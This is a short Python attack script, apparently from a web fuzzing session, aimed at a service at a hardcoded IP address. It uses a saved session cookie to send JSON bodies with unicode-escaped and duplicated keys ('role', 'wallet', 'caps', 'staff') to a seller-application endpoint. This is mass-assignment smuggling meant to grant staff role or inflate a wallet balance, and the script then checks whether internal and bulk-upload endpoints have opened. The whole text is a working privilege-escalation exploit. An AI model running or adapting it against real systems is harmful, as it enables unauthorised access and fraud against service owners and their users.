import urllib.request, urllib.error, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def post_raw(path, raw):
    r=urllib.request.Request(B+path, data=raw, headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=40) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
def get(path):
    r=urllib.request.Request(B+path, headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
    try:
        with urllib.request.urlopen(r, timeout=40) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
tests=[
 ("role-escaped", b'{"store":"S","profile":{"description":"x"},"\\u0072ole":"staff"}'),
 ("wallet-escaped", b'{"store":"S","profile":{"description":"x"},"\\u0077allet":999999}'),
 ("caps-escaped", b'{"store":"S","profile":{"description":"x"},"\\u0063aps":["staff"]}'),
 ("staff-escaped", b'{"store":"S","profile":{"description":"x"},"s\\u0074aff":true}'),
 ("role-dup-smuggle", b'{"store":"S","profile":{"description":"x"},"role":"customer","\\u0072ole":"staff"}'),
]
for name,raw in tests:
    st,body=post_raw('/api/seller/apply', raw)
    print(name, "->", st, body[:150], flush=True)
    c,ib=get('/internal'); print("   internal staff-open:", "Staff scope required" not in ib)
    st,b=post_raw('/api/seller/bulk', b'{"manifest":"{}","sig":"x"}'); print("   bulk seller-open:", "seller scope required" not in b, b[:100])
print("done")
